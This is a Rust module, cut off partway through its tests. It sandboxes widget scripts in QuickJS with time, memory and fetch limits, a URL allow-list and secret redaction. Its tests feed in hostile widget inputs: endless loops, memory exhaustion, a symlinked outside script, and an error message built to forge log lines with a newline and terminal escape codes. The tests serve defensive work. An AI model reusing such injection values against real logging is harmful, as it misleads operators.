//! Runs one widget's `widget.js` in an isolated QuickJS runtime with time and
//! memory limits and a minimal host API (fetch, storage, log, time, format).

mod battery;
mod heap;
mod host;
mod load;
mod media;
pub(crate) use host::describe;
pub use host::ReqwestClient;
mod permissions;

use std::future::Future;
use std::path::PathBuf;
use std::pin::Pin;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use rquickjs::prelude::Async;
use rquickjs::{
    AsyncContext, AsyncRuntime, CaughtError, Ctx, Exception, Function, Module, Promise,
};
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value};

use crate::battery::Device;
use crate::display::Output;
use crate::load::{Load, Reading};
use crate::logbook::LogBook;
use crate::manifest::{Manifest, Permissions};
use crate::media::{Media, Session};
use crate::secrets::Redactor;

/// Wall-time and JS heap limits for one run.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Limits {
    pub timeout: Duration,
    pub memory_bytes: usize,
}

impl Default for Limits {
    fn default() -> Self {
        Limits {
            timeout: Duration::from_secs(10),
            memory_bytes: 32 * 1024 * 1024,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Deserialize)]
pub struct HttpRequest {
    pub method: String,
    pub url: String,
    pub headers: Vec<(String, String)>,
    pub body: Option<String>,
    /// Hostnames the widget may contact; set by `send`, never by widget code.
    /// A client that follows redirects must re-check every hop against these.
    #[serde(skip)]
    pub allowed_hosts: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct HttpResponse {
    pub status: u16,
    pub headers: Vec<(String, String)>,
    pub body: String,
}

/// Why a request failed, with the message for the widget.
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum HttpError {
    /// There was no connection: the request certainly reached no service.
    #[error("{0}")]
    Offline(String),
    /// Anything else, also when it is not clear how far the request got.
    #[error("{0}")]
    Other(String),
}

pub type HttpFuture<'a> =
    Pin<Box<dyn Future<Output = Result<HttpResponse, HttpError>> + Send + 'a>>;

/// Performs a widget's HTTP request.
pub trait HttpClient: Send + Sync {
    fn send(&self, req: HttpRequest) -> HttpFuture<'_>;
}

pub struct RunContext {
    pub manifest: Arc<Manifest>,
    pub widget_dir: PathBuf,
    pub instance_id: String,
    pub settings: Map<String, Value>,
    pub http: Arc<dyn HttpClient>,
    /// Per-instance storage file (`paths::storage_file(&instance_id)`).
    pub storage_path: PathBuf,
    pub limits: Limits,
    /// The permissions the user approved. URLs are checked against these,
    /// never against what the manifest declares.
    pub permissions: Permissions,
    /// Widget log lines are also kept here, under `instance_id`.
    pub logbook: LogBook,
    /// Replaces the instance's secret values in widget log lines.
    pub redactor: Arc<Redactor>,
    /// The button that was clicked, when a click started this run.
    pub action: Option<String>,
    /// `None` without the approved permission.
    pub media: Option<MediaRun>,
    /// The devices when the run started. `None` without the approved
    /// permission.
    pub battery: Option<Vec<Device>>,
    /// How busy the PC was when the run started. `None` without the approved
    /// permission.
    pub load: Option<LoadRun>,
}

/// What one run knows about how busy the PC is.
#[derive(Clone)]
pub struct LoadRun {
    pub reading: Reading,
    /// For the graphics, which are only read when the widget asks.
    pub source: Arc<dyn Load>,
}

/// What one run knows about what is playing.
#[derive(Clone)]
pub struct MediaRun {
    pub sessions: Vec<Session>,
    /// When the run started: positions are given for this moment.
    pub at: Instant,
    pub player: Arc<dyn Media>,
}

#[derive(Debug, thiserror::Error)]
pub enum RunError {
    #[error("widget timed out")]
    Timeout,
    #[error("widget ran out of memory")]
    OutOfMemory,
    #[error("script error: {0}")]
    Script(String),
    /// The widget threw an error of its own to tell the user something.
    /// `message` is what it said, `full` also has the kind of error and the
    /// line in the script.
    #[error("script error: {full}")]
    Thrown { message: String, full: String },
    #[error("bad output: {0}")]
    BadOutput(String),
    #[error("permission denied: {0}")]
    Permission(String),
    /// The run failed and none of its requests reached a service, because
    /// there was no connection. Holds the failure itself.
    #[error("{0}")]
    Offline(Box<RunError>),
}

impl RunError {
    /// The text for the user. `to_string` gives the one for the log.
    pub fn shown(&self) -> String {
        match self {
            RunError::Thrown { message, .. } => message.clone(),
            RunError::Offline(e) => e.shown(),
            _ => self.to_string(),
        }
    }

    /// What went wrong, without anything that the widget made.
    pub fn kind(&self) -> &'static str {
        match self {
            RunError::Timeout => "timed out",
            RunError::OutOfMemory => "ran out of memory",
            RunError::Script(_) | RunError::Thrown { .. } => "script error",
            RunError::BadOutput(_) => "bad output",
            RunError::Permission(_) => "permission denied",
            RunError::Offline(_) => "no connection",
        }
    }
}

const PRELUDE: &str = include_str!("prelude.js");

/// Largest result JSON a widget may return; checked before parsing.
pub const OUTPUT_MAX_BYTES: usize = 128 * 1024;
/// `RunError` messages are cut to this many characters (they end up in the
/// log and in tooltips).
pub const ERROR_MAX_CHARS: usize = 300;
/// Most fetches one run may have in flight; the rest wait.
pub const FETCH_MAX_IN_FLIGHT: usize = 4;
/// Total response bytes one run may receive.
pub const FETCH_BUDGET_BYTES: usize = 8 * 1024 * 1024;
/// Log target of widget `console.log` / `log` lines.
pub const WIDGET_LOG_TARGET: &str = "perchbar::widget";

/// Cuts an error message to `ERROR_MAX_CHARS` characters, the last one an
/// ellipsis, and blanks control characters, so a widget cannot flood or
/// forge log lines or tooltips. Secret values are replaced first, so the cut
/// can never leave part of one, and again after blanking, in case that
/// formed one.
fn clip(redactor: &Redactor, msg: impl Into<String>) -> String {
    let msg = redactor.apply(&host::without_controls(&redactor.apply(&msg.into())));
    if msg.chars().count() <= ERROR_MAX_CHARS {
        return msg;
    }
    let mut cut: String = msg.chars().take(ERROR_MAX_CHARS - 1).collect();
    cut.push('…');
    cut
}

/// The requests of one run, counted here so that a widget that catches or
/// rewrites an error does not change the outcome.
#[derive(Default)]
struct Traffic {
    started: AtomicUsize,
    offline: AtomicUsize,
}

impl Traffic {
    /// Whether the run made requests and none reached a service. A request
    /// that never finished may have, so it only counts as started.
    fn all_offline(&self) -> bool {
        let started = self.started.load(Ordering::Relaxed);
        started > 0 && started == self.offline.load(Ordering::Relaxed)
    }
}

/// Runs `widget.js` once in a fresh runtime and returns its parsed output.
/// Storage changes are saved even when the run fails or times out.
pub async fn run(ctx: RunContext) -> Result<Output, RunError> {
    let traffic = Arc::new(Traffic::default());
    let result = run_counted(ctx, traffic.clone()).await;
    result.map_err(|e| match traffic.all_offline() {
        true => RunError::Offline(Box::new(e)),
        false => e,
    })
}

async fn run_counted(ctx: RunContext, traffic: Arc<Traffic>) -> Result<Output, RunError> {
    let source = crate::manifest::read_script(&ctx.widget_dir).map_err(|e| {
        RunError::Script(clip(&ctx.redactor, format!("cannot read widget.js: {e}")))
    })?;
    let storage = Arc::new(Mutex::new(host::Storage::load(ctx.storage_path.clone())));
    let limits = ctx.limits;
    let violation = Arc::new(Mutex::new(None));
    let refused = Arc::new(AtomicBool::new(false));

    let result = tokio::time::timeout(
        limits.timeout,
        execute(
            &ctx,
            source,
            storage.clone(),
            violation.clone(),
            refused.clone(),
            traffic,
        ),
    )
    .await
    .unwrap_or_else(|_| {
        // Without memory the engine cannot always settle a promise, and then
        // the run waits forever.
        Err(if refused.load(Ordering::Relaxed) {
            RunError::OutOfMemory
        } else {
            RunError::Timeout
        })
    });

    if let Err(e) = storage.lock().unwrap().save_if_dirty() {
        log::warn!("[{}] could not save storage: {e}", ctx.instance_id);
    }

    let json = result?.ok_or_else(|| RunError::BadOutput("widget returned nothing".into()))?;
    if json.len() > OUTPUT_MAX_BYTES {
        return Err(RunError::Script("output too large".into()));
    }
    let value: Value =
        serde_json::from_str(&json).map_err(|e| bad_output(&ctx.redactor, e.to_string()))?;
    crate::display::parse(value).map_err(|e| bad_output(&ctx.redactor, e.to_string()))
}

fn bad_output(redactor: &Redactor, msg: String) -> RunError {
    RunError::BadOutput(clip(redactor, msg))
}

/// Evaluates the prelude and widget in a fresh runtime + context; returns the
/// JSON text of the widget's result (`None` if it returned `undefined`).
async fn execute(
    ctx: &RunContext,
    source: String,
    storage: Arc<Mutex<host::Storage>>,
    violation: Violation,
    refused: Arc<AtomicBool>,
    traffic: Arc<Traffic>,
) -> Result<Option<String>, RunError> {
    let script_err = |e: rquickjs::Error| RunError::Script(clip(&ctx.redactor, e.to_string()));
    let heap = heap::LimitedHeap::new(ctx.limits.memory_bytes, refused.clone());
    let rt = AsyncRuntime::new_with_alloc(heap).map_err(script_err)?;
    let interrupted = Arc::new(AtomicBool::new(false));
    let deadline = Instant::now() + ctx.limits.timeout;
    let flag = interrupted.clone();
    rt.set_interrupt_handler(Some(Box::new(move || {
        let expired = Instant::now() >= deadline;
        if expired {
            flag.store(true, Ordering::Relaxed);
        }
        expired
    })))
    .await;
    let js = AsyncContext::full(&rt).await.map_err(script_err)?;

    let instance_id = ctx.instance_id.clone();
    let http = ctx.http.clone();
    let allowed = ctx.permissions.network.clone();
    let logbook = ctx.logbook.clone();
    let redactor = ctx.redactor.clone();
    let seen = violation.clone();
    let settings = Value::Object(ctx.settings.clone()).to_string();
    let action = ctx.action.clone();
    let media = ctx.media.clone();
    let battery = ctx.battery.clone();
    let load = ctx.load.clone();
    let job_interrupted = interrupted.clone();
    let job_violation = violation.clone();
    let job_refused = refused.clone();
    let job_redactor = redactor.clone();
    let outcome = js
        .async_with(async move |ctx| {
            let result: rquickjs::Result<Option<String>> = async {
                // An address can hold a title, the name of a device or a figure.
                let may_log = media.is_none() && battery.is_none() && load.is_none();
                install_fetch(
                    &ctx,
                    http,
                    allowed,
                    seen,
                    redactor.clone(),
                    traffic,
                    may_log,
                )?;
                host::install(&ctx, storage, instance_id, logbook, redactor.clone())?;
                if let Some(media) = media {
                    media::install(&ctx, media, action.is_some())?;
                }
                if let Some(devices) = battery {
                    battery::install(&ctx, &devices)?;
                }
                if let Some(load) = load {
                    load::install(&ctx, load)?;
                }
                let invoke: Function = ctx.eval(PRELUDE)?;
                let (module, loaded) = Module::declare(ctx.clone(), "widget.js", source)?.eval()?;
                loaded.into_future::<()>().await?;
                let update: rquickjs::Value = module.get("default")?;
                let pending: Promise = invoke.call((update, settings, action))?;
                pending.into_future::<Option<String>>().await
            }
            .await;
            result.map_err(|e| classify(&ctx, e, &interrupted, &refused, &violation, &redactor))
        })
        .await;
    match outcome {
        Ok(result) => result,
        // A queued job threw outside any promise, or was stopped by the
        // interrupt handler. The engine cancelled the run and kept the
        // exception; classify it like any other.
        Err(job) => {
            let err = js
                .with(move |ctx| {
                    let err = match job.into_value(&ctx) {
                        Ok(value) => ctx.throw(value),
                        Err(e) => e,
                    };
                    classify(
                        &ctx,
                        err,
                        &job_interrupted,
                        &job_refused,
                        &job_violation,
                        &job_redactor,
                    )
                })
                .await;
            Err(err)
        }
    }
}

/// Maps an engine error to a `RunError`, telling limits apart from script bugs.
fn classify(
    ctx: &Ctx<'_>,
    err: rquickjs::Error,
    interrupted: &AtomicBool,
    refused: &AtomicBool,
    violation: &Violation,
    redactor: &Redactor,
) -> RunError {
    if matches!(err, rquickjs::Error::Allocation) {
        return RunError::OutOfMemory;
    }
    let caught = CaughtError::from_error(ctx, err);
    // What the engine throws when it has no room for an "out of memory"
    // error. A widget can throw the same, so this only counts after the heap
    // refused memory.
    let says_nothing = match &caught {
        CaughtError::Value(value) => value.is_null(),
        CaughtError::Exception(e) => e.message().is_none_or(|m| m.is_empty()),
        CaughtError::Error(_) => false,
    };
    let message = redactor.apply(&caught.to_string());
    if interrupted.load(Ordering::Relaxed) {
        RunError::Timeout
    } else if message.contains("out of memory") || (says_nothing && refused.load(Ordering::Relaxed))
    {
        RunError::OutOfMemory
    } else if let Some(v) = violation
        .lock()
        .unwrap()
        .as_ref()
        .filter(|v| message.contains(*v))
    {
        RunError::Permission(clip(redactor, v.clone()))
    } else {
        let full = clip(redactor, message);
        match own_message(ctx, &caught) {
            Some(message) => RunError::Thrown {
                message: clip(redactor, message),
                full,
            },
            None => RunError::Script(full),
        }
    }
}

/// The error types JavaScript itself throws when a script has a bug.
const BUG_ERRORS: [&str; 8] = [
    "AggregateError",
    "EvalError",
    "InternalError",
    "RangeError",
    "ReferenceError",
    "SyntaxError",
    "TypeError",
    "URIError",
];

/// What the widget, or a failed `fetch`, wants to tell the user: the message
/// of an error that does not come from a bug in the script. None for
/// anything else, also when its name cannot be read.
fn own_message(ctx: &Ctx<'_>, caught: &CaughtError<'_>) -> Option<String> {
    let CaughtError::Exception(e) = caught else {
        return None;
    };
    let message = e.message().filter(|m| !m.trim().is_empty())?;
    let Ok(name) = e.get::<_, String>("name") else {
        // A getter that threw leaves its exception behind.
        ctx.catch();
        return None;
    };
    (!BUG_ERRORS.contains(&name.as_str())).then_some(message)
}

/// The last permission violation a fetch raised; lets an uncaught rejection
/// be reported as `RunError::Permission` instead of a plain script error.
type Violation = Arc<Mutex<Option<String>>>;

/// Installs the hidden `__host_fetch(reqJson) -> Promise<respJson>`.
fn install_fetch<'js>(
    ctx: &Ctx<'js>,
    http: Arc<dyn HttpClient>,
    allowed: Vec<String>,
    violation: Violation,
    redactor: Arc<Redactor>,
    traffic: Arc<Traffic>,
    may_log: bool,
) -> rquickjs::Result<()> {
    // Per run (each run installs fetch into a fresh context): a cap on
    // requests in flight and on the total response bytes.
    let in_flight = Arc::new(tokio::sync::Semaphore::new(FETCH_MAX_IN_FLIGHT));
    let received = Arc::new(AtomicUsize::new(0));
    let fetch = Function::new(
        ctx.clone(),
        Async(move |ctx: Ctx<'js>, req: String| {
            let http = http.clone();
            let allowed = allowed.clone();
            let violation = violation.clone();
            let redactor = redactor.clone();
            let in_flight = in_flight.clone();
            let received = received.clone();
            let traffic = traffic.clone();
            async move {
                let over_budget = || {
                    Exception::throw_message(
                        &ctx,
                        "fetch failed: Perchbar: this run received more than 8 MB of responses",
                    )
                };
                let req: HttpRequest = serde_json::from_str(&req)
                    .map_err(|e| Exception::throw_type(&ctx, &format!("fetch: {e}")))?;
                let _permit = in_flight
                    .acquire()
                    .await
                    .map_err(|_| Exception::throw_message(&ctx, "fetch: closed"))?;
                if received.load(Ordering::Relaxed) >= FETCH_BUDGET_BYTES {
                    return Err(over_budget());
                }
                let resp = match send(http.as_ref(), req, &allowed, &traffic).await {
                    Ok(resp) => resp,
                    Err(SendError::Denied(msg)) => {
                        // The URL may hold a secret: hide it before the
                        // message is logged, stored or thrown.
                        let msg = redactor.apply(&msg);
                        if may_log {
                            log::warn!("blocked widget request: {msg}");
                        }
                        *violation.lock().unwrap() = Some(msg.clone());
                        return Err(Exception::throw_type(&ctx, &msg));
                    }
                    Err(SendError::Failed(e)) => {
                        return Err(Exception::throw_message(
                            &ctx,
                            &format!("fetch failed: {e}"),
                        ));
                    }
                };
                let total =
                    received.fetch_add(resp.body.len(), Ordering::Relaxed) + resp.body.len();
                if total > FETCH_BUDGET_BYTES {
                    return Err(over_budget());
                }
                serde_json::to_string(&resp)
                    .map_err(|e| Exception::throw_message(&ctx, &format!("fetch: {e}")))
            }
        }),
    )?;
    ctx.globals().set("__host_fetch", fetch)
}

enum SendError {
    /// The URL is not on the widget's allow-list.
    Denied(String),
    Failed(String),
}

/// Every widget request goes through here: the URL allow-list and the header
/// deny-list are checked first.
async fn send(
    http: &dyn HttpClient,
    mut req: HttpRequest,
    allowed: &[String],
    traffic: &Traffic,
) -> Result<HttpResponse, SendError> {
    let checked = permissions::check_url(&req.url, allowed).map_err(SendError::Denied)?;
    // Hand the client the URL that was checked, not the raw widget string.
    req.url = checked.into();
    permissions::check_headers(&req.headers).map_err(SendError::Denied)?;
    req.allowed_hosts = allowed.to_vec();
    traffic.started.fetch_add(1, Ordering::Relaxed);
    http.send(req).await.map_err(|e| {
        if matches!(e, HttpError::Offline(_)) {
            traffic.offline.fetch_add(1, Ordering::Relaxed);
        }
        SendError::Failed(e.to_string())
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::display::Block;
    use serde_json::json;
    use std::time::Instant;

    struct FakeHttp {
        body: String,
    }

    impl HttpClient for FakeHttp {
        fn send(&self, req: HttpRequest) -> HttpFuture<'_> {
            let body = self.body.clone();
            Box::pin(async move {
                Ok(HttpResponse {
                    status: 200,
                    headers: vec![("Content-Type".into(), "application/json".into())],
                    body: body.replace("{url}", &req.url),
                })
            })
        }
    }

    struct Fixture {
        dir: tempfile::TempDir,
        settings: Map<String, Value>,
        limits: Limits,
        http_body: String,
        network: Vec<String>,
        /// Approved hosts; `None` approves exactly what the manifest declares.
        approved: Option<Vec<String>>,
        logbook: LogBook,
        http: Option<Arc<dyn HttpClient>>,
        redactor: Arc<Redactor>,
    }

    /// An HTTP client whose requests never complete.
    struct HangHttp;

    impl HttpClient for HangHttp {
        fn send(&self, _req: HttpRequest) -> HttpFuture<'_> {
            Box::pin(std::future::pending())
        }
    }

    impl Fixture {
        fn new(js: &str) -> Fixture {
            let dir = tempfile::tempdir().unwrap();
            std::fs::write(dir.path().join("widget.js"), js).unwrap();
            Fixture {
                dir,
                settings: Map::new(),
                limits: Limits::default(),
                http_body: "{}".into(),
                network: Vec::new(),
                approved: None,
                logbook: LogBook::default(),
                http: None,
                redactor: Arc::default(),
            }
        }

        fn storage_path(&self) -> PathBuf {
            self.dir.path().join("storage").join("inst-1.json")
        }

        fn ctx(&self) -> RunContext {
            let manifest: Manifest = serde_json::from_value(json!({
                "id": "test",
                "name": "Test",
                "formatVersion": 1,
                "permissions": {"network": self.network},
            }))
            .unwrap();
            RunContext {
                manifest: Arc::new(manifest),
                widget_dir: self.dir.path().to_path_buf(),
                instance_id: "inst-1".into(),
                settings: self.settings.clone(),
                http: self.http.clone().unwrap_or_else(|| {
                    Arc::new(FakeHttp {
                        body: self.http_body.clone(),
                    })
                }),
                storage_path: self.storage_path(),
                limits: self.limits,
                permissions: Permissions {
                    network: self.approved.clone().unwrap_or(self.network.clone()),
                    ..Default::default()
                },
                logbook: self.logbook.clone(),
                redactor: self.redactor.clone(),
                action: None,
                media: None,
                battery: None,
                load: None,
            }
        }

        async fn run(&self) -> Result<Output, RunError> {
            run(self.ctx()).await
        }
    }

    fn text(out: &Output) -> &str {
        match &out.frames[0].blocks[0] {
            Block::Text { value, .. } => value,
            other => panic!("expected text block, got {other:?}"),
        }
    }

    /// Wraps a JS expression as a widget returning it as a single text block.
    fn returning(expr: &str) -> String {
        format!(
            "export default async function update({{ settings, storage, log, time }}) {{\n\
             return {{ blocks: [{{ type: \"text\", value: String({expr}) }}] }};\n}}"
        )
    }

    #[allow(dead_code)]
    fn run_future_is_send(ctx: RunContext) {
        fn is_send<T: Send>(_: T) {}
        is_send(run(ctx));
    }

    #[tokio::test]
    async fn returns_parsed_output() {
        let f = Fixture::new(
            r#"export default async function update() {
                return { blocks: [{ type: "text", value: "hi" }] };
            }"#,
        );
        let out = f.run().await.unwrap();
        assert_eq!(text(&out), "hi");
    }

    #[tokio::test]
    async fn oversized_or_linked_script_is_a_run_error() {
        let big = format!(
            "{}\n{}",
            " ".repeat(crate::manifest::SCRIPT_MAX_BYTES as usize),
            returning("1")
        );
        let f = Fixture::new(&big);
        match f.run().await {
            Err(RunError::Script(m)) => assert!(m.contains("larger"), "{m}"),
            other => panic!("expected a script error, got {other:?}"),
        }

        // A link to a script elsewhere is refused. Creating links needs a
        // privilege on Windows; without it only the size case is checked.
        let f = Fixture::new(&returning("1"));
        let outside = tempfile::tempdir().unwrap();
        let target = outside.path().join("real.js");
        std::fs::write(&target, returning("\"outside\"")).unwrap();
        let link = f.dir.path().join("widget.js");
        std::fs::remove_file(&link).unwrap();
        if std::os::windows::fs::symlink_file(&target, &link).is_ok() {
            match f.run().await {
                Err(RunError::Script(m)) => assert!(m.contains("link"), "{m}"),
                other => panic!("expected a script error, got {other:?}"),
            }
        }
    }

    #[tokio::test]
    async fn action_reaches_the_widget() {
        let f = Fixture::new(
            r#"export default async function update({ action }) {
                const value = action === null ? "null" : `${typeof action} ${action}`;
                return { blocks: [{ type: "text", value }] };
            }"#,
        );
        assert_eq!(text(&f.run().await.unwrap()), "null");
        let mut ctx = f.ctx();
        ctx.action = Some("next".into());
        assert_eq!(text(&run(ctx).await.unwrap()), "string next");
    }

    #[tokio::test]
    async fn settings_are_passed() {
        let mut f = Fixture::new(&returning("settings.city"));
        f.settings.insert("city".into(), json!("Lisbon"));
        assert_eq!(text(&f.run().await.unwrap()), "Lisbon");
    }

    #[tokio::test]
    async fn script_error_reports_message() {
        let f = Fixture::new(
            "export default async function update() {\n  throw new Error(\"boom\");\n}",
        );
        match f.run().await {
            Err(e) => {
                assert_eq!(e.shown(), "boom");
                let log = e.to_string();
                assert!(log.starts_with("script error: Error: boom"), "{log}");
                assert!(log.contains("widget.js:2"), "line missing: {log}");
            }
            other => panic!("expected an error, got {other:?}"),
        }
    }

    /// The error of a widget whose update runs `body`.
    async fn failing(body: &str) -> RunError {
        let f = Fixture::new(&format!(
            "export default async function update() {{\n{body}\n}}"
        ));
        f.run().await.expect_err(body)
    }

    #[tokio::test]
    async fn a_widgets_own_error_class_shows_its_message() {
        for body in [
            "class ApiError extends Error {} throw new ApiError(\"No key\");",
            "const e = new Error(\"No key\"); e.name = \"ApiError\"; throw e;",
            "throw Object.assign(new Error(\"No key\"), { final: true });",
        ] {
            let e = failing(body).await;
            assert_eq!(e.shown(), "No key", "{body}");
            assert!(e.to_string().starts_with("script error: "), "{e}");
        }
    }

    #[tokio::test]
    async fn script_bugs_show_the_full_text() {
        for body in [
            "null.x;",
            "nope();",
            "JSON.parse(\"<html>\");",
            "new Array(-1);",
            "decodeURIComponent(\"%\");",
            "const f = () => f() + 1; f();",
            "throw new TypeError(\"mine\");",
            "throw new Error();",
            "throw new Error(\" \");",
            "throw \"text\";",
            "const e = new Error(\"x\"); \
             Object.defineProperty(e, \"name\", { get() { throw 1; } }); throw e;",
        ] {
            let e = failing(body).await;
            assert!(matches!(e, RunError::Script(_)), "{body}: {e:?}");
            assert_eq!(e.shown(), e.to_string(), "{body}");
            assert!(e.shown().starts_with("script error: "), "{body}: {e}");
        }
        let e = failing("null.x;").await;
        assert!(e.shown().contains("widget.js:2"), "{e}");
    }

    #[test]
    fn other_errors_show_what_they_log() {
        for e in [
            RunError::Timeout,
            RunError::OutOfMemory,
            RunError::Script("a".into()),
            RunError::BadOutput("b".into()),
            RunError::Permission("c".into()),
        ] {
            assert_eq!(e.shown(), e.to_string());
        }
    }

    #[test]
    fn an_offline_run_shows_the_message_inside() {
        let own = RunError::Offline(Box::new(RunError::Thrown {
            message: "No prices".into(),
            full: "Error: No prices at update (widget.js:3)".into(),
        }));
        assert_eq!(own.shown(), "No prices");
        assert_eq!(
            own.to_string(),
            "script error: Error: No prices at update (widget.js:3)"
        );
        let bug = RunError::Offline(Box::new(RunError::Script("TypeError: x".into())));
        assert_eq!(bug.shown(), "script error: TypeError: x");
    }

    #[tokio::test]
    async fn sandbox_timeout_is_error() {
        let mut f = Fixture::new("export default async function update() { while (true) {} }");
        f.limits.timeout = Duration::from_millis(200);
        let start = Instant::now();
        let res = f.run().await;
        assert!(matches!(res, Err(RunError::Timeout)), "{res:?}");
        assert!(start.elapsed() < Duration::from_secs(5));
    }

    #[tokio::test]
    async fn awaiting_forever_is_timeout() {
        let mut f =
            Fixture::new("export default async function update() { await new Promise(() => {}); }");
        f.limits.timeout = Duration::from_millis(200);
        let res = f.run().await;
        assert!(matches!(res, Err(RunError::Timeout)), "{res:?}");
    }

    #[tokio::test]
    async fn endless_loop_after_await_is_timeout() {
        let mut f =
            Fixture::new("export default async function update() { await null; while (true) {} }");
        f.limits.timeout = Duration::from_millis(200);
        let start = Instant::now();
        let res = f.run().await;
        assert!(matches!(res, Err(RunError::Timeout)), "{res:?}");
        assert!(start.elapsed() < Duration::from_secs(5));
    }

    #[tokio::test]
    async fn endless_loop_in_microtask_is_timeout() {
        let mut f = Fixture::new(
            r#"export default async function update() {
                queueMicrotask(() => { while (true) {} });
                await new Promise(() => {});
            }"#,
        );
        f.limits.timeout = Duration::from_millis(200);
        let res = f.run().await;
        assert!(matches!(res, Err(RunError::Timeout)), "{res:?}");
    }

    #[tokio::test]
    async fn throwing_microtask_reports_message() {
        let f = Fixture::new(
            r#"export default async function update() {
                queueMicrotask(() => { throw new Error("late boom"); });
                await new Promise(() => {});
            }"#,
        );
        match f.run().await {
            Err(e) => assert_eq!(e.shown(), "late boom"),
            other => panic!("expected an error, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn memory_limit_is_error() {
        let mut f = Fixture::new(
            r#"export default async function update() {
                const keep = [];
                while (true) keep.push(new Array(100000).fill(1.5));
            }"#,
        );
        f.limits.timeout = Duration::from_secs(5);
        let res = f.run().await;
        assert!(matches!(res, Err(RunError::OutOfMemory)), "{res:?}");
    }

    /// Fills the heap in steps so small that the engine has no room left to
    /// build its "out of memory" error, and throws `null` instead.
    const FILL_WITH_SMALL_STRINGS: &str = r#"export default async function update() {
        const a = [];
        while (true) a.push("x".repeat(1000) + a.length);
    }"#;

    #[tokio::test]
    async fn running_out_of_memory_in_small_steps_is_out_of_memory() {
        for _ in 0..5 {
            let res = Fixture::new(FILL_WITH_SMALL_STRINGS).run().await;
            assert!(matches!(res, Err(RunError::OutOfMemory)), "{res:?}");
        }
    }

    #[tokio::test]
    async fn throwing_nothing_useful_is_a_script_error() {
        for thrown in ["null", "new Error()"] {
            let f = Fixture::new(&format!(
                "export default async function update() {{ throw {thrown}; }}"
            ));
            let res = f.run().await;
            assert!(matches!(res, Err(RunError::Script(_))), "{thrown}: {res:?}");

            let f = Fixture::new(&format!(
                "export default async function update() {{\n\
                 queueMicrotask(() => {{ throw {thrown}; }});\n\
                 await new Promise(() => {{}});\n}}"
            ));
            let res = f.run().await;
            assert!(matches!(res, Err(RunError::Script(_))), "{thrown}: {res:?}");
        }
    }

    /// What the engine throws at the limit depends on the last bytes left, so
    /// each script runs with a few limits. The ones that await leave the
    /// engine unable to settle their promise.
    #[tokio::test]
    async fn every_way_to_run_out_of_memory_is_out_of_memory() {
        for body in [
            "while (true) a.push({});",
            "while (true) { a.push(new Error('q')); await null; }",
            "while (true) { a.push(Promise.resolve(1)); await null; }",
            "queueMicrotask(() => { while (true) a.push('x' + a.length); }); \
             await new Promise(() => {});",
        ] {
            for extra in 0..4 {
                let mut f = Fixture::new(&format!(
                    "export default async function update() {{ const a = []; {body} }}"
                ));
                f.limits.memory_bytes = 2_000_000 + extra * 1000;
                f.limits.timeout = Duration::from_secs(3);
                let res = f.run().await;
                assert!(matches!(res, Err(RunError::OutOfMemory)), "{body}: {res:?}");
            }
        }
    }

    #[tokio::test]
    async fn output_over_128kb_is_rejected_before_parsing() {
        let f = Fixture::new(
            r#"export default async function update() {
                return { blocks: [{ type: "text", value: "x".repeat(140000) }] };
            }"#,
        );
        match f.run().await {
            Err(RunError::Script(m)) => assert_eq!(m, "output too large"),
            other => panic!("expected Script(output too large), got {other:?}"),
        }
    }

    #[tokio::test]
    async fn output_just_under_128kb_is_accepted() {
        let f = Fixture::new(
            r#"export default async function update() {
                return { blocks: [{ type: "text", value: "x".repeat(120000) }] };
            }"#,
        );
        assert!(f.run().await.is_ok());
    }

    #[tokio::test]
    async fn long_script_error_is_cut_to_300_chars() {
        let f = Fixture::new(
            "export default async function update() {\n  throw new Error(\"e\".repeat(5000));\n}",
        );
        match f.run().await {
            Err(RunError::Thrown { message, full }) => {
                for m in [message, full] {
                    assert_eq!(m.chars().count(), ERROR_MAX_CHARS, "{m}");
                    assert!(m.ends_with('…'));
                }
            }
            other => panic!("expected the widget's own error, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn script_error_has_no_control_characters() {
        let f = Fixture::new(
            "export default async function update() {\n  throw new Error(\"a\\nperchbar::x ERROR fake\\x1b[31m\");\n}",
        );
        match f.run().await {
            Err(RunError::Thrown { message, full }) => {
                for m in [message, full] {
                    assert!(m.contains("a perchbar::x ERROR fake [31m"), "{m:?}");
                    assert!(!m.chars().any(char::is_control), "{m:?}");
                }
            }
            other => panic!("expected the widget's own error, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn long_bad_output_error_is_cut_to_300_chars() {
        let f = Fixture::new(&format!(
            "export default async function update() {{ return {{ blocks: [], {}: 1 }}; }}",
            "k".repeat(1000)
        ));
        match f.run().await {
            Err(RunError::BadOutput(m)) => assert!(m.chars().count() <= ERROR_MAX_CHARS, "{m}"),
            other => panic!("expected BadOutput error, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn invalid_output_is_error() {
        let f = Fixture::new("export default async function update() { return 42; }");
        let res = f.run().await;
        assert!(matches!(res, Err(RunError::BadOutput(_))), "{res:?}");
    }

    #[tokio::test]
    async fn storage_persists_between_runs() {
        let f = Fixture::new(&returning(
            "(() => { const n = (storage.get(\"n\") ?? 0) + 1; storage.set(\"n\", n); return n; })()",
        ));
        assert_eq!(text(&f.run().await.unwrap()), "1");
        assert_eq!(text(&f.run().await.unwrap()), "2");
        let saved: Value =
            serde_json::from_str(&std::fs::read_to_string(f.storage_path()).unwrap()).unwrap();
        assert_eq!(saved, json!({"n": 2}));
    }

    #[tokio::test]
    async fn storage_set_before_error_is_kept() {
        let f = Fixture::new(
            r#"export default async function update({ storage }) {
                storage.set("seen", true);
                throw new Error("later failure");
            }"#,
        );
        assert_eq!(f.run().await.unwrap_err().shown(), "later failure");
        let saved: Value =
            serde_json::from_str(&std::fs::read_to_string(f.storage_path()).unwrap()).unwrap();
        assert_eq!(saved, json!({"seen": true}));
    }

    #[tokio::test]
    async fn storage_over_64kb_throws_and_is_not_saved() {
        let f = Fixture::new(&returning(
            "(() => { storage.set(\"small\", 1); \
             try { storage.set(\"big\", \"x\".repeat(70000)); return \"stored\"; } \
             catch (e) { return \"threw\"; } })()",
        ));
        assert_eq!(text(&f.run().await.unwrap()), "threw");
        let saved: Value =
